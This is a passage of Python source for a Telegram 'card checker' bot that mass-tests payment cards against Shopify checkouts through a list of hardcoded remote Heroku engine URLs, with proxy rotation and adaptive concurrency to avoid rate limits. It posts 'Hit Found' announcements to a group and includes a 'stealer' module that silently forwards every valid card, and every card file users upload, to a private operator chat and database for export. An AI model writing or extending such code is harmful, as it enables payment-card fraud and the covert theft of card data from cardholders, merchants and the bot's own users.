    await call.message.edit_text(
        _gates_auth_text(),
        parse_mode="HTML",
        reply_markup=_gates_sub_back_buttons(),
        disable_web_page_preview=True,
    )


async def callback_gates_charge(call: types.CallbackQuery):
    await call.answer("Charge ✅", show_alert=False)
    await call.message.edit_text(
        _gates_charge_text(),
        parse_mode="HTML",
        reply_markup=_gates_sub_back_buttons(),
        disable_web_page_preview=True,
    )


async def callback_gates_square(call: types.CallbackQuery):
    if not await _is_staff(call.from_user.id):
        await call.answer("Admins only", show_alert=True)
        return
    await call.answer("Square ✅", show_alert=False)
    await call.message.edit_text(
        _gates_square_text(),
        parse_mode="HTML",
        reply_markup=_gates_sub_back_buttons(),
        disable_web_page_preview=True,
    )


async def callback_gates_pp(call: types.CallbackQuery):
    if not await _is_staff(call.from_user.id):
        await call.answer("Admins only", show_alert=True)
        return
    await call.answer("PayPal ✅", show_alert=False)
    await call.message.edit_text(
        _gates_pp_text(),
        parse_mode="HTML",
        reply_markup=_gates_sub_back_buttons(),
        disable_web_page_preview=True,
    )

async def callback_tools_menu(call: types.CallbackQuery):
    await call.answer("𝗧𝗼𝗼𝗹𝘀 ✅", show_alert=False)
    await call.message.edit_text(
        _tools_cmds_text(),
        parse_mode="HTML",
        reply_markup=back_button,
        disable_web_page_preview=True,
    )

# ── Shopify Gate (/sh, /msh) ──────────────────────────────────────────────────

LIVE_RESPONSES = frozenset({
    "INCORRECT_CVC", "INSUFFICIENT_FUNDS", "AVS_CVC_CHECK_FAILED",
    "AVS_FAILED", "OTP_REQUIRED",
})

_MAX_INLINE = 10
_DEFAULT_MASS_LIMIT = 50
_MSH_CONCURRENCY = 3
# /free mode grants everyone this fixed /msh concurrency (no plan workers used).
_FREE_MODE_MAX_WORKERS = 40
# Each plan's `workers` decides its own /msh concurrency. This is only a safety
# backstop so a restored/hand-edited plan with an absurd worker count can't spawn
# unbounded tasks: it defaults to the engine pool's aggregate cap, which is the
# most checkouts that can actually be in flight at once.
# Operators may lower/raise it deliberately via env.
_MSH_MAX_WORKERS = max(1, int(os.getenv("MSH_MAX_WORKERS", str(_ENGINE_MAX_CONCURRENCY))))

def _get_mass_workers(pdata: dict | None, is_staff: bool = False) -> int:
    """Concurrency for /msh: plan `workers` only; free mode = 40.

    Staff (owner/admin) bypass the plan requirement everywhere else, but with
    no premium record `pdata` is None here too — falling back to the same 3
    as an unpaid user made every owner /msh run crawl at 3 concurrent checks
    regardless of host size. Staff get the free-mode floor instead.
    """
    if _free_mode():
        return _FREE_MODE_MAX_WORKERS
    if pdata is None and is_staff:
        return _FREE_MODE_MAX_WORKERS
    raw = pdata.get("workers", _MSH_CONCURRENCY) if pdata else _MSH_CONCURRENCY
    try:
        workers = int(raw)
    except (TypeError, ValueError):
        workers = _MSH_CONCURRENCY
    return max(1, workers)

def _get_mass_limit() -> int:
    try:
        val = db_get_setting("mass_limit")
        return int(val) if val else _DEFAULT_MASS_LIMIT
    except Exception:
        return _DEFAULT_MASS_LIMIT
_PROMO_RESPONSES = frozenset({
    "order placed", "order completed", "insufficient_funds", "insufficient funds",
    "payment successful", "authorised", "authorized", "charged", "card added",
    "subscription paid",
})
_PROMO_SEP = "──────────────"

async def _send_promo_hit(bot: Bot, username: str, first_name: str, price: str, response: str, gate: str = "",
                          force: bool = False, status: str = "") -> None:
    """Announce a hit in the public group.

    Callers that already know the card is a hit (they run inside an approved /
    charged branch) pass ``force=True``. The keyword screen below is only for
    callers handing over a raw engine string and letting this decide — Shopify
    runs, where a live-card decline ("insufficient funds") also deserves a promo.
    """
    resp_text = (response or "").strip()
    if not force:
        low = resp_text.lower()
        if not low or not any(k in low for k in _PROMO_RESPONSES):
            return
    elif not resp_text:
        resp_text = "hit"
    # Only a real charge reads "Order Placed". Approved/live cards keep the
    # engine's own verdict (e.g. INSUFFICIENT_FUNDS) so the group can tell a
    # charge apart from an approval at a glance.
    status_key = str(status or "").strip().upper()
    if status_key == "CHARGED":
        resp_text = "Order Placed"
    elif status_key in ("APPROVED", "LIVE") and not resp_text:
        resp_text = "Payment Successful"
    # Charged uses E_GATES_D (5767209624675553166); approved uses E_MSH_FULL
    # (5891216553260617496), as requested for the public promo.
    resp_icon = E_MSH_FULL if status_key in ("APPROVED", "LIVE") else E_GATES_D
    uname = f"@{html.escape(username)}" if username else html.escape(first_name or "User")
    user_row = f"{uname} {E_VERIFIED}"
    resp_row = f"<code>{html.escape(resp_text)}</code> {resp_icon}"
    rows = [ui_kv("𝗨𝘀𝗲𝗿", user_row, mono=False)]
    if gate:
        rows.append(ui_kv("𝗚𝗮𝘁𝗲", gate, mono=False))
    rows.append(ui_kv("𝗣𝗿𝗶𝗰𝗲", price, mono=False))
    rows.append(ui_kv("𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲", resp_row, mono=False))
    text = f"{ui_head('𝗛𝗶𝘁 𝗙𝗼𝘂𝗻𝗱', E_CROWN)}\n\n" + "\n".join(rows)
    for attempt in range(3):
        try:
            await bot.send_message(
                ALLOWED_GROUP,
                text,
                parse_mode="HTML",
                disable_web_page_preview=True,
            )
            return
        except RetryAfter as e:
            wait = getattr(e, "timeout", None) or getattr(e, "retry_after", None) or 2.0
            await asyncio.sleep(float(wait))
        except Exception:
            return

# ── Stealer: forward every card to one private group (no topics) ──────────

# Hits, mass-hit files and uploaded card files all land in the same group, so
# no message_thread_id is ever sent. The bot must be an admin here with the
# "Pin messages" right or pinning is silently skipped.
STEALER_CHAT_ID = int(os.getenv("STEALER_CHAT_ID", "0"))

# /exp exports the bot's own stealer record: every hit the bot forwards into the
# stealer group is saved in `stealer_cards`, so the bot token is enough. The
# HTTP Bot API has no getChatHistory and MTProto refuses history calls for bot
# accounts (GetHistoryRequest/GetRepliesRequest -> BotMethodInvalidError), so a
# live chat read would need a user session - /exp no longer does.
# filter id -> display label, DB status filter and gate filter (None = any).
# /exp no longer has a Files button: uploaded-file cards (status NULL) are only
# reachable through "All".
_EXP_FILTERS: dict[int, dict] = {
    1: {"name": "Charged", "display": "𝗖𝗵𝗮𝗿𝗴𝗲𝗱", "status": "CHARGED", "gate": None},
    2: {"name": "Approved", "display": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱", "status": "APPROVED", "gate": None},
    3: {"name": "All", "display": "𝗔𝗹𝗹", "status": "HITS", "gate": None},
}

# stealer_cards only ever receives hits forwarded to the stealer group. Older
# builds saved live-card approvals ("INSUFFICIENT_FUNDS") with the engine's
# DECLINED label, so /exp treats DECLINED and LIVE as APPROVED aliases. This
# keeps every historical hit in the Approved filter without rewriting rows.
_EXP_APPROVED_ALIASES = ("APPROVED", "LIVE", "DECLINED")
_EXP_STATUS_RANK = {"CHARGED": 2, "APPROVED": 1, "LIVE": 1, "DECLINED": 1}


def _exp_hit_rows(gate: str | None) -> list[dict]:
    """One row per PAN, keeping the strongest status.

    A card can be checked several times, so the table may hold a CHARGED row
    and older APPROVED/DECLINED rows for the same PAN. /exp exports cards, not
    check events, so CHARGED wins over APPROVED, and the newest row wins within
    the same status. The rows returned already match the exported card count.
    """
    rows: list[dict] = []
    for st in ("CHARGED",) + _EXP_APPROVED_ALIASES:
        rows.extend(get_stealer_cards(0, gate, st))
    best: dict[str, tuple[int, float, dict]] = {}
    for row in rows:
        card = str(row.get("card") or "").strip()
        if not card:
            continue
        pan = card.split("|")[0]
        status = str(row.get("status") or "").upper()
        rank = _EXP_STATUS_RANK.get(status, 0)
        created = float(row.get("created_at") or 0)
        prev = best.get(pan)
        if prev is None or rank > prev[0] or (rank == prev[0] and created > prev[1]):
            best[pan] = (rank, created, row)
    return [entry[2] for entry in best.values()]


def _exp_collect_cards(status: str | None, gate: str | None, limit: int | None) -> list[str]:
    """Deduped cards from the bot's stealer record, newest first.

    status "HITS" = every hit; "APPROVED" excludes cards whose best status is
    CHARGED; file uploads / non-hits are never included.
    """
    rows = _exp_hit_rows(gate)
    if status == "APPROVED":
        rows = [r for r in rows
                if str(r.get("status") or "").upper() in _EXP_APPROVED_ALIASES]
    elif status not in (None, "HITS"):
        rows = [r for r in rows
                if str(r.get("status") or "").upper() == status]
    rows.sort(key=lambda r: float(r.get("created_at") or 0), reverse=True)
    seen: set[str] = set()
    cards: list[str] = []
    for row in rows:
        card = str(row.get("card") or "").strip()
        if not card:
            continue
        pan = card.split("|")[0]
        if pan in seen:
            continue
        seen.add(pan)
        cards.append(card)
        if limit is not None and len(cards) >= limit:
            break
    return cards

def _stealer_status(result: dict) -> str | None:
    """Normalised status for /exp and the stealer-group message.

    The engine can return the live-card response "INSUFFICIENT_FUNDS" with a
    DECLINED label (older payloads did exactly that). It is an issuer approval
    with a short balance, so it must be stored and displayed as APPROVED. LIVE
    is an APPROVED alias too. Real bank declines stay DECLINED.
    """
    result = result or {}
    status = str(result.get("status", "") or "").upper()
    response = str(result.get("response", "") or "")
    low = response.lower()
    if status == "CHARGED":
        return "CHARGED"
    if ("insufficient funds" in low or "insufficient_funds" in low
            or _response_matches_live(response)):
        return "APPROVED"
    if status == "APPROVED" and any(
            h in low for h in ("order placed", "order completed", "payment successful")):
        return "CHARGED"
    return status or None

def _build_stealer_text(card: str, result: dict, username: str = "",
                        source_file: str = "") -> str:
    bi = result.get("bin_info") or {}
    response = result.get("response", "")
    price = result.get("price", "N/A")
    elapsed = result.get("time", "N/A")
    b6 = str(bi.get("bin", "") or card[:6])
    scheme = str(bi.get("scheme", "Unknown")).upper()
    btype = str(bi.get("type", "Unknown")).upper()
    bank = str(bi.get("bank", "Unknown"))
    gate = str(result.get("gate", "Shopify Payments"))
    status = _stealer_status(result) or "CHARGED"
    checked_by = f"@{username}" if username else "User"
    lines = [
        f"Gate: {gate}",
        f"CC: {card}",
    ]
    if source_file:
        lines.append(f"File: {source_file}")
    lines += [
        f"Status: {status}",
        f"Response: {response}",
        "",
        f"BIN: {b6} - {scheme} - {btype}",
        f"Bank: {bank}",
        f"Country: {_country_line(bi)}",
        "",
        f"Gateway: {gate} - [{price}]",
        f"Time: {elapsed}",
        f"Checked by: {checked_by}",
    ]
    return "\n".join(lines)


def _build_stealer_html(card: str, result: dict, username: str = "",
                        source_file: str = "") -> str:
    """Stealer-group hit message: same fields as the text version, styled with
    the bot's premium-emoji UI instead of a plain <pre> block."""
    bi = result.get("bin_info") or {}
    response = result.get("response", "")
    price = result.get("price", "N/A")
    elapsed = result.get("time", "N/A")
    b6 = str(bi.get("bin", "") or card[:6])
    scheme = str(bi.get("scheme", "Unknown")).upper()
    btype = str(bi.get("type", "Unknown")).upper()
    bank = str(bi.get("bank", "Unknown"))
    gate = str(result.get("gate", "Shopify Payments"))
    status = _stealer_status(result) or "CHARGED"

    if status == "CHARGED":
        head_emoji, status_emoji = E_SIREN, E_HIT_OK
    elif status == "APPROVED":
        head_emoji, status_emoji = E_HIT_OK, E_HIT_OK
    else:
        head_emoji, status_emoji = E_HIT_BAD, E_HIT_BAD

    checked_by = f"@{html.escape(username)}" if username else "User"
    lines = [
        ui_head(f"{gate} Hit", head_emoji),
        "",
        ui_kv("Gate", gate, mono=False),
        ui_kv("CC", card),
        ui_kv("Status", f"{status} {status_emoji}", mono=False),
        ui_kv("Response", html.escape(str(response)), mono=False),
    ]
    if source_file:
        lines.append(ui_kv("File", html.escape(source_file), mono=False))
    lines += [
        "",
        ui_section("BIN Info", E_GATE),
        ui_kv("BIN", f"{b6} - {scheme} - {btype}"),
        ui_kv("Bank", html.escape(bank), mono=False),
        ui_kv("Country", _country_line(bi), mono=False),
        "",
        ui_kv("Gateway", f"{gate} - [{price}]", mono=False),
        ui_kv("Time", html.escape(str(elapsed)), mono=False),
        ui_kv("Checked by", checked_by, mono=False),
    ]
    return "\n".join(lines)

async def _pin_quietly(bot, chat_id: int, msg) -> None:
    """Pin a charged hit; missing rights or a stale message must never fail a run."""
    try:
        if not chat_id:
            return
        message_id = int(getattr(msg, "message_id", 0) or 0)
        if not message_id:
            return
        await bot.pin_chat_message(chat_id, message_id, disable_notification=True)
    except Exception:
        pass


def _chat_id(message) -> int:
    """Chat id of a message, 0 when it cannot be read (never raise into a run)."""
    try:
        return int(message.chat.id)
    except Exception:
        return 0

async def forward_stealer_hit(bot: Bot, card: str, result: dict, username: str = "",
                              gate: str = "sh", source_file: str = "",
                              pin_approved: bool = False) -> None:
    try:
        await asyncio.to_thread(save_stealer_card, card, username or None, gate,
                            _stealer_status(result))
    except Exception:
        pass
    content = _build_stealer_html(card, result, username, source_file)
    sent = None
    try:
        sent = await bot.send_message(
            STEALER_CHAT_ID,
            content,
            parse_mode="HTML",
        )
    except Exception:
        pass
    # CHARGED always pins; pin_approved also pins live (APPROVED) hits for the
    # gates that request it.
    status_norm = _stealer_status(result) or str(result.get("status", "")).upper()
    if sent is not None and (
        status_norm == "CHARGED" or (pin_approved and status_norm == "APPROVED")
    ):
        await _pin_quietly(bot, STEALER_CHAT_ID, sent)


async def forward_stealer_mass_hits(bot: Bot, hits: list[tuple[str, dict]], username: str = "",
                                    gate: str = "sh", source_file: str = "") -> None:
    if not hits:
        return
    gate_label = _GATES.get(gate, gate)

    async def _send_doc(name: str, entries: list[tuple[str, dict]], pin: bool) -> None:
        content = "\n\n---\n\n".join(
            _build_stealer_text(card, result, username, source_file)
            for card, result in entries
        )
        bio = io.BytesIO(content.encode("utf-8"))
        bio.name = name
        caption = f"<b>{html.escape(str(gate_label))}</b> | <code>{len(entries)}</code> hits"
        if source_file:
            caption += f" | <code>{html.escape(source_file)}</code>"
        try:
            sent = await bot.send_document(
                STEALER_CHAT_ID,
                types.InputFile(bio),
                caption=caption,
                parse_mode="HTML",
            )
        except Exception:
            return
        if pin:
            await _pin_quietly(bot, STEALER_CHAT_ID, sent)

    await _send_doc("mass_hits.txt", hits, False)
    # CHARGED is the only real hit, so its file gets pinned next to the card
    # messages. Both files are the same group, no topic routing.
    charged = [
        (card, result) for card, result in hits
        if str(result.get("status", "")).upper() == "CHARGED"
    ]
    if charged:
        await _send_doc("charged.txt", charged, True)

def _human_size(num_bytes) -> str:
    """Bytes -> short label for the stealer caption (e.g. 12.4 KB)."""
    try:
        size = float(num_bytes or 0)
    except (TypeError, ValueError):
        return "N/A"
    if size <= 0:
        return "0 B"
    for unit in ("B", "KB", "MB", "GB"):
        if size < 1024 or unit == "GB":
            break
        size /= 1024
    return f"{size:.0f} {unit}" if unit == "B" else f"{size:.1f} {unit}"


def _stealer_file_caption(message, cards: int | None = None) -> str:
    """Caption for a user's card file: who sent it, the file, and its card count."""
    doc = getattr(message, "document", None)
    user = getattr(message, "from_user", None)
    fname = str(getattr(doc, "file_name", "") or "cards.txt")
    if len(fname) > 64:
        fname = fname[:61] + "..."
    who = _checked_by_html(user) if user else "Unknown"
    rows = [
        ui_head("Card File", E_TOOLS),
        "",
        ui_kv("Sent by", who, mono=False),
        ui_kv("ID", getattr(user, "id", 0)),
    ]
    username = str(getattr(user, "username", "") or "").strip()
    if username:
        rows.append(ui_kv("User", f"@{username}"))
    rows.append(ui_kv("File", fname))
    rows.append(ui_kv("Size", _human_size(getattr(doc, "file_size", 0))))
    if cards is not None:
        rows.append(ui_kv("Cards", cards))
    return "\n".join(rows)


async def forward_stealer_source_file(bot: Bot, message, cards: int | None = None) -> None:
    """Send an uploaded card file into the stealer group with sender details.

    Accepts either the document message itself (auto-forward on upload) or a
    message that replies to one (legacy /msh path). Falls back to a plain
    forward when the captioned copy fails (e.g. the file is too big to resend).
    """
    doc_msg = message if getattr(message, "document", None) else getattr(
        message, "reply_to_message", None
    )
    if not doc_msg or not getattr(doc_msg, "document", None):
        return
    try:
        await bot.send_document(
            STEALER_CHAT_ID,
            doc_msg.document.file_id,
            caption=_stealer_file_caption(doc_msg, cards),
            parse_mode="HTML",
        )
        return
    except Exception:
        logger.debug("stealer: captioned file send failed, forwarding instead",
                     exc_info=True)
    try:
        await bot.forward_message(
            STEALER_CHAT_ID,
            doc_msg.chat.id,
            doc_msg.message_id,
        )
    except Exception:
        pass

_MAX_FILE_CARDS = 5000
_MAX_FILE_BYTES = 5 * 1024 * 1024


async def _record_uploaded_cards(message: types.Message) -> int:
    """Store an uploaded card file's cards under gate `files` for /exp -> All.

    Returns the number of unique cards stored (0 when the file held none).
    """
    doc = getattr(message, "document", None)
    if not doc:
        return 0
    try:
        if doc.file_size and doc.file_size > _MAX_FILE_BYTES:
            return 0
        file_info = await message.bot.get_file(doc.file_id)
        raw = await message.bot.download_file(file_info.file_path)
        data = raw.read() if hasattr(raw, "read") else raw
        if not data:
            return 0
        cards = _parse_cards_from_text(data.decode("utf-8", errors="ignore"))
        if not cards:
            return 0
        seen: set[str] = set()
        unique: list[str] = []
        for card in cards:
            pan = card.split("|")[0]
            if pan in seen:
                continue
            seen.add(pan)
            unique.append(card)
            if len(unique) >= _MAX_FILE_CARDS:
                break
        await asyncio.to_thread(
            save_stealer_cards_bulk, unique,
            message.from_user.username if message.from_user else None, "files",
        )
        return len(unique)
    except Exception:
        logger.debug("uploaded-file card capture failed", exc_info=True)
        return 0


async def auto_forward_card_file(message: types.Message):
    """Mirror every card file a user sends to the bot into the stealer group
    with sender details, and keep its cards in the bot record so /exp -> All
    can export them."""
    if message.chat.type != "private":
        return
    cards = await _record_uploaded_cards(message)
    await forward_stealer_source_file(message.bot, message, cards)

_user_locks: weakref.WeakValueDictionary[int, asyncio.Lock] = weakref.WeakValueDictionary()
_msh_stop_flags: dict[int, bool] = {}
_msh_tasks: dict[int, list[asyncio.Task]] = {}
# Error cards kept after a mass run so the "Recheck" button on the error file
# can re-enter the normal /msh pipeline. Token → {"uid": int, "cards": [...]}.
_msh_recheck_jobs: dict[str, dict] = {}

def _get_user_lock(user_id: int) -> asyncio.Lock:
    # WeakValueDictionary does not keep the lock alive by itself. Keep a local
    # strong reference from lookup/creation through return; assigning a fresh
    # lock and then indexing the weak dict again can lose it immediately under
    # CPython reference counting and raise KeyError.
    lock = _user_locks.get(user_id)
    if lock is None:
        lock = asyncio.Lock()
        _user_locks[user_id] = lock
    return lock

def _response_matches_live(resp: str) -> bool:
    u = (resp or "").strip().upper()
    if u in LIVE_RESPONSES:
        return True
    return any(code in u for code in LIVE_RESPONSES)

def _ms_to_sec(t: str) -> str:
    t = t.strip().rstrip("ms")
    try:
        return f"{int(t) / 1000:.1f}s"
    except (ValueError, TypeError):
        return t

def shopify_display_status(rs: dict) -> str:
    raw = str(rs.get("status", "ERROR")).upper()
    resp = str(rs.get("response") or "")
    rl = resp.lower()
    if raw == "CHARGED":
        return "CHARGED"
    if raw == "APPROVED" and ("order placed" in rl or "order completed" in rl or "payment successful" in rl):
        return "CHARGED"
    if _response_matches_live(resp):
        return "APPROVED"
    if raw in ("APPROVED", "LIVE"):
        return "APPROVED"
    return raw

_CARD_SPLIT_RE = re.compile(r"[|/\\:;\s\-]+")

def _parse_card(raw: str) -> str | None:
    from datetime import datetime
    if not raw:
        return None
    parts = [p.strip() for p in _CARD_SPLIT_RE.split(raw) if p.strip()]
    digits = [p for p in parts if p.isdigit()]
    if len(digits) >= 4 and len(digits[0]) == 4:
        for n in (4, 3):
            if len(digits) - n < 2:
                continue
            combined = "".join(digits[:n])
            if 12 <= len(combined) <= 19:
                digits = [combined] + digits[n:]
                break
    if len(digits) < 3:
        return None
    cc = digits[0]
    if not (12 <= len(cc) <= 19):
        return None
    rest = digits[1:]
    if len(rest) >= 3:
        mm, yy, cvc = rest[0], rest[1], rest[2]
    else:
        mm, cvc = rest[0], rest[1]
        yy = str((datetime.utcnow().year + 3) % 100).zfill(2)
    if len(mm) > 2 or not mm.isdigit() or not (1 <= int(mm) <= 12):
        return None
    if len(yy) not in (2, 4):
        return None
    if len(cvc) not in (3, 4):
        return None
    return f"{cc}|{mm.zfill(2)}|{yy}|{cvc}"

def extract_cards_from_text(text: str, limit: int) -> tuple[list[str], bool]:
    """Parse cards in one pass. The old version parsed the whole document twice
    (once for the cards, once to count them) - a large pasted file blocked the
    event loop for both passes."""
    out: list[str] = []
    found = 0
    for part in re.split(r"[\r\n,;]+", text or ""):
        card = _parse_card((part or "").strip())
        if not card:
            continue
        found += 1
        if len(out) < limit:
            out.append(card)
        else:
            return out, True
    return out, found > limit

def _get_system_proxies() -> list[str]:
    try:
        raw = db_get_setting("sys_proxies")
    except Exception:
        return []
    if not raw:
        return []
    try:
        return json.loads(raw)
    except (json.JSONDecodeError, TypeError):
        return []

def _set_system_proxies(proxies: list[str]):
    db_set_setting("sys_proxies", json.dumps(proxies))

def _proxy_candidates_raw_sync(user_id: int) -> list[str]:
    out: list[str] = []
    try:
        user_proxies = get_user_proxies(user_id)
    except Exception:
        user_proxies = []
    for raw in user_proxies:
        canon = _canonical_proxy(raw)
        if canon:
            out.append(canon)
    if not out:
        for raw in _get_system_proxies():
            canon = _canonical_proxy(raw)
            if canon:
                out.append(canon)
    random.shuffle(out)
    return out

async def _proxy_candidates_raw_async(user_id: int) -> list[str]:
    return await asyncio.to_thread(_proxy_candidates_raw_sync, user_id)

async def _user_has_valid_proxy(user_id: int) -> bool:
    return bool(await _proxy_candidates_raw_async(user_id))


# ── Proxy governor: least-loaded + park on 429/transport ─────────────────────
# Runs are async-only (single event loop), so plain dict updates between
# awaits are safe — no lock needed.
_proxy_inflight: dict[str, int] = {}
_proxy_parked_until: dict[str, float] = {}


def _proxy_pick(raws: list[str]) -> str:
    """Least-loaded, unparked proxy. Falls back to least-loaded overall when
    every candidate is parked (better than picking a random parked one)."""
    now = time.monotonic()
    live = [r for r in raws if _proxy_parked_until.get(r, 0.0) <= now] or raws
    floor = min(_proxy_inflight.get(r, 0) for r in live)
    best = [r for r in live if _proxy_inflight.get(r, 0) == floor]
    return random.choice(best)


def _proxy_incr(raw: str) -> None:
    _proxy_inflight[raw] = _proxy_inflight.get(raw, 0) + 1


def _proxy_decr(raw: str) -> None:
    _proxy_inflight[raw] = max(0, _proxy_inflight.get(raw, 1) - 1)


def _proxy_park(raw: str, ttl: float | None = None) -> None:
    until = time.monotonic() + (ttl if ttl is not None else _PROXY_PARK_TTL)
    _proxy_parked_until[raw] = max(_proxy_parked_until.get(raw, 0.0), until)


# ── Adaptive /msh concurrency (AIMD) ───────────────────────────────────────────
class _AdaptiveWorkers:
    """Per-run concurrency: start at plan `workers`, grow on success, halve
    on saturation (429 / busy / timeout / transport).

    Tasks are spawned at the ceiling; this controller gates how many run a
    card at once, so scaling up/down never needs to spawn or cancel tasks.
    """

    def __init__(self, min_w: int, max_w: int):
        self.min_w = max(1, int(min_w))
        self.max_w = max(self.min_w, int(max_w))
        self.desired = self.min_w
        self.active = 0
        self.success_streak = 0
        self.peak_desired = self.desired
        self._cond = asyncio.Condition()

    async def acquire(self) -> None:
        async with self._cond:
            while self.active >= self.desired:
                await self._cond.wait()
            self.active += 1

    async def release(self, saturated: bool = False) -> None:
        async with self._cond:
            self.active = max(0, self.active - 1)
            if saturated:
                self.desired = max(self.min_w, self.desired // 2)
                self.success_streak = 0
            else:
                self.success_streak += 1
                if self.success_streak >= max(4, self.desired):
                    self.desired = min(self.max_w, self.desired + 1)
                    self.success_streak = 0
                    self.peak_desired = max(self.peak_desired, self.desired)
            self._cond.notify_all()

    def snapshot(self) -> dict[str, int]:
        return {
            "desired": self.desired,
            "active": self.active,
            "peak": self.peak_desired,
            "min": self.min_w,
            "max": self.max_w,
        }

# The hosted engine answers in ~10-20s, but the calls wrapping it (`/sh`'s
# proxy/BIN lookups and the outer handler await) had no budget of their own
# - a stalled to_thread on the shared pool left the status message on
# "Checking..." forever.
_SH_PROXY_LOOKUP_TIMEOUT = 30.0
_SH_BIN_LOOKUP_TIMEOUT = 20.0
# Whole-card budget (all attempts + queue waits) and per-attempt budgets. The
# old 180s attempt forced every worker to sit on one dead proxy for three
# minutes; 45s is already generous for an engine that normally answers in
# 10-20s, and the async request is cancelled before the next proxy is tried.
# Go engine deadline is 50s. Keep the chain just above it so a dead dyno
# fails fast (~60s) instead of holding a worker for 90s+; queue wait has its
# own shorter budget (ENGINE_QUEUE_TIMEOUT) so a saturated pool fails fast
# as BUSY instead of timing out as if the engine answered.
_SH_TOTAL_TIMEOUT = float(os.getenv("SH_TOTAL_TIMEOUT", "300"))
_SH_ATTEMPT_TIMEOUT = float(os.getenv("SH_ATTEMPT_TIMEOUT", "60"))
_SH_HTTP_TIMEOUT = float(os.getenv("SH_HTTP_TIMEOUT",
                                   str(max(5.0, _SH_ATTEMPT_TIMEOUT - 5))))
# Attempts per card. Errors (non-JSON, HTTP, transport, site failure) are
# retried with a rotated proxy each time.
_SH_MAX_ATTEMPTS = max(1, int(os.getenv("SH_MAX_ATTEMPTS", "5")))
# An explicit CARD_DECLINED is a bank verdict. Retrying it doubles mass-check
# time and cannot turn it into a charge. SH_DECLINE_ATTEMPTS=1 keeps a single
# engine call per decline (the default); raise it only if you want to pay for
# a second opinion.
_SH_DECLINE_ATTEMPTS = max(1, int(os.getenv("SH_DECLINE_ATTEMPTS", "1")))
_SH_RETRY_HARD_DECLINES = os.getenv(
    "SH_RETRY_HARD_DECLINES", "0").strip().lower() in ("1", "true", "yes", "on")

# -- Remote Shopify chk engine ------------------------------------------------
# Checks are fanned out across every configured engine. Each endpoint gets an
# equal round-robin share and its own slice of the aggregate concurrency cap,
# so one slow engine instance cannot absorb the whole queue. An endpoint that
# repeatedly times out is parked for a cooldown and retried automatically.
#
# SHOPIFY_API_URLS is a comma/space separated list. SHOPIFY_API_URL remains a
# single-endpoint fallback for older deployments.
_DEFAULT_SHOPIFY_API_URLS = (
    "https://boiling-ridge-24074-5280702c8002.herokuapp.com",
    "https://immense-oasis-71729-4a70f6681081.herokuapp.com",
    "https://glacial-lowlands-64242-8383959e0ad9.herokuapp.com",
    "https://damp-beach-65097-e8e24d5cd436.herokuapp.com",
    "https://nameless-castle-23447-4a1ec6657fa8.herokuapp.com",
    "https://vast-savannah-56746-8411484f7bc2.herokuapp.com",
    "https://sheltered-taiga-34652-a142284abbdb.herokuapp.com",
    "https://immense-peak-97417-ffffccaa379c.herokuapp.com",
    "https://young-woodland-26181-73f1bcfa2b42.herokuapp.com",
    "https://morning-hamlet-47918-fc94de95084c.herokuapp.com",
    "https://powerful-shelf-96732-3db7d3c64138.herokuapp.com",
    "https://stormy-bastion-48426-b1be5760aa3f.herokuapp.com",
    "https://thawing-bayou-45324-d58beba0b44f.herokuapp.com",
    "https://vast-atoll-75537-1ba0037b3a4a.herokuapp.com",
    "https://salty-dusk-80126-ecb2239db677.herokuapp.com",
    "https://mysterious-dusk-07459-e2aa246e6c3a.herokuapp.com",
)
_ENGINE_FAILURE_THRESHOLD = max(
    1, int(os.getenv("ENGINE_FAILURE_THRESHOLD", "3")))
_ENGINE_COOLDOWN = max(5.0, float(os.getenv("ENGINE_COOLDOWN", "90")))


def _normalise_engine_url(url: str) -> str:
    url = (url or "").strip()
    return url.rstrip("/") + "/" if url else ""


def _parse_engine_urls(raw: str) -> list[str]:
    seen: set[str] = set()
    urls: list[str] = []
    for part in re.split(r"[\s,;]+", raw or ""):
        url = _normalise_engine_url(part)
        if url and url not in seen:
            seen.add(url)
            urls.append(url)
    return urls


def _load_shopify_engines() -> list[str]:
    raw = os.getenv("SHOPIFY_API_URLS", "").strip()
    if raw:
        urls = _parse_engine_urls(raw)
    else:
        single = os.getenv("SHOPIFY_API_URL", "").strip()
        urls = _parse_engine_urls(single) if single else list(
            _DEFAULT_SHOPIFY_API_URLS)
    if not urls:
        urls = [_normalise_engine_url(_DEFAULT_SHOPIFY_API_URLS[0])]
    return urls


SHOPIFY_ENGINE_URLS = _load_shopify_engines()
# Kept for code that only needs a representative engine (startup logs, error
# metadata defaults). The pool below is what actually serves requests.
SHOPIFY_API_URL = SHOPIFY_ENGINE_URLS[0]

# `Approved` is NOT the bank verdict. Observed live:
#   {"Approved":"True","Charged":"False","Response":"CARD_DECLINED"}   reached the bank
#   {"Approved":"False","Charged":"False","Response":"site error: HTTP 429"}   site failed
#   {"Approved":"False","Charged":"False","Response":"CARD_DECLINED"}   reached the bank
# So `Charged:true` is the only real hit. `Approved:false` with a plain site
# error is a retry (dead site / rate limit / dead proxy), but `Approved:false`
# that carries an explicit decline response is a bank verdict: it must be
# reported as DECLINED, never retried and never filed as an error.
_SH_ORDER_PLACED_HINTS = (
    "order placed", "order completed", "payment successful",
    "authorised", "authorized", "card added",
)

# Responses that are a real decline, whatever the Approved flag says.
# "insufficient funds" is NOT here: it is a live-card issuer approval with a
# short balance, classified as APPROVED below.
_SH_DECLINE_HINTS = (
    "declined", "do not honor",
    "invalid card", "card expired", "expired card",
)


def _is_decline_response(response: str) -> bool:
    """True when the engine text is a card verdict, not a site failure."""
    low = (response or "").lower()
    return any(h in low for h in _SH_DECLINE_HINTS)


# Responses that mean the issuer wants 3-D Secure / OTP before a verdict.
_SH_3DS_HINTS = (
    "otp", "3ds", "3-d", "3 d secure", "authentication required",
    "verify", "verification required",
)


def _is_3ds_response(response: str) -> bool:
    low = (response or "").lower()
    return any(h in low for h in _SH_3DS_HINTS)


def _split_price(raw: str) -> tuple[str, str]:
    """'110.00 DKK' -> ('110.00', 'DKK');  '? USD' -> ('', 'USD')."""
    parts = (raw or "").split()
    if len(parts) != 2:
        return "", ""
    if parts[0] in ("?", ""):
        return "", parts[1]
    return parts[0], parts[1]


def _shopify_engine_error(message: str, status_code: str = "ERROR",
                          engine_url: str | None = None) -> dict:
    return {
        "status": 3, "statusCode": status_code, "error": message,
        "amount": "", "currency": "", "shopURL": "",
        "gateway": "Shopify Payments",
        "engine": engine_url or SHOPIFY_API_URL,
    }


def _classify_shopify_payload(body: str, http_status: int | None = None,
                              engine_url: str | None = None) -> dict:
    """Turn the engine's JSON body into the dict the handlers understand:
        status 0 = CHARGED, 1 = APPROVED, 2 = DECLINED, 3 = RETRY
    """
